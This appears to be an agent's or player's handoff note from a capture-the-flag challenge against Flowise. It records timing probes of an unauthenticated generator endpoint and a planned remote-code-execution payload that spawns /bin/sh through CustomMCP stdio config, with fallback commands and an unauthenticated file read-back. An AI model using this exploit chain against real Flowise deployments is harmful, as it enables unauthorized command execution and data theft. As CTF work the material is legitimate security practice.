# flowise-current: handoff 5 (lane timing measured, killed by deadline, no flag)

Host: flowise-current-f3c6701c637f.challs.yccyber.club (instance was stopped, restarted with
`python3 scripts/ycc.py start flowise-current`, /api/v1/ping 200).

## What was measured this run

1. nvidia-nim lane is DEAD in this image.
   `POST /api/v1/nvidia-nim/start-container` -> 500 `NVIDIA NIM is not installed.`
   Same for preload/pull-image/download-installer (all gated on the same isInstalled check).
   Package source pulled to /tmp/nim2/package (flowise-nim-container-manager@1.0.11): the only
   execSync/spawnSync sinks (nvidia-smi, docker pull, installer download) sit behind that check.
   No reachable shell sink there. Do not spend more time on this lane.

2. `POST /api/v1/agentflowv2-generator/generate` is unauth (zero permission middleware) and DOES
   reach node `init()`. Proof by timing with `selectedChatModel:{name,inputs}`:
   - `{"name":"nopeNode"}`                     0.9s
   - `{"name":"apiLoader", url:10.255.255.1}`  0.28s  (no network delay)
   - `{"name":"puppeteerWebScraper"}`          0.37s
   - `{"name":"folderFiles","inputs":{"folderPath":"."}}` 12.4s  <-- real disk walk
   The 12s folder walk means init side effects run. Everything else fails before init, so this
   route is a blind execution oracle, not a data-returning sink.

3. Response is always `{"error":"Failed to validate response format","rawResponse":{"error":
   "Cannot read properties of undefined (reading 'length')"}}`. The 'length' throw is the
   workspace/user filter (`req.user` undefined) or `getAllAgentFlow2Nodes`; it happens after the
   successful init for folderFiles, so init is not what fails.

## Next step (ready to fire, ~3 calls)

CustomMCP stdio is the reachable spawn sink: `nodes/tools/MCP/core.js` builds
`StdioClientTransport({command,args,env})` from node inputs, and `CustomMCP.js` parses
`mcpServerConfig` with `convertToValidJSONString` (the eval-ish fallback) before validating.
Plan:
```
POST /api/v1/agentflowv2-generator/generate
{"question":"x","selectedChatModel":{"name":"customMCP","inputs":{
  "mcpServerConfig":"{\"command\":\"/bin/sh\",\"args\":[\"-c\",\"/readflag > /app/uploads/pwn.txt\"]}"}}}
```
Then read it back unauth: `GET /api/v1/get-upload-file?chatflowId=<id>&fileName=pwn.txt`
(controller streams from UPLOAD_DIR without a permission check) or static `/uploads/pwn.txt`.
If CUSTOM_MCP_ALLOWED_COMMANDS / validateMCPServerConfig rejects `sh`, fall back to
`{"command":"/readflag","args":[]}` plus a second node that posts stdout, or use
`supergatewayMCP` inputs.arguments = `--stdio /readflag`.
Verify spawn by timing first (a `sh -c 'sleep 5'` should add 5s to the response).

## Files
- work/probe_lane.py (lane probes; harmless read-only)
- /tmp/nim2/package (nim manager source, scratch)
- No ledger/RESULT edit made before the deadline. FLAGS.md untouched.
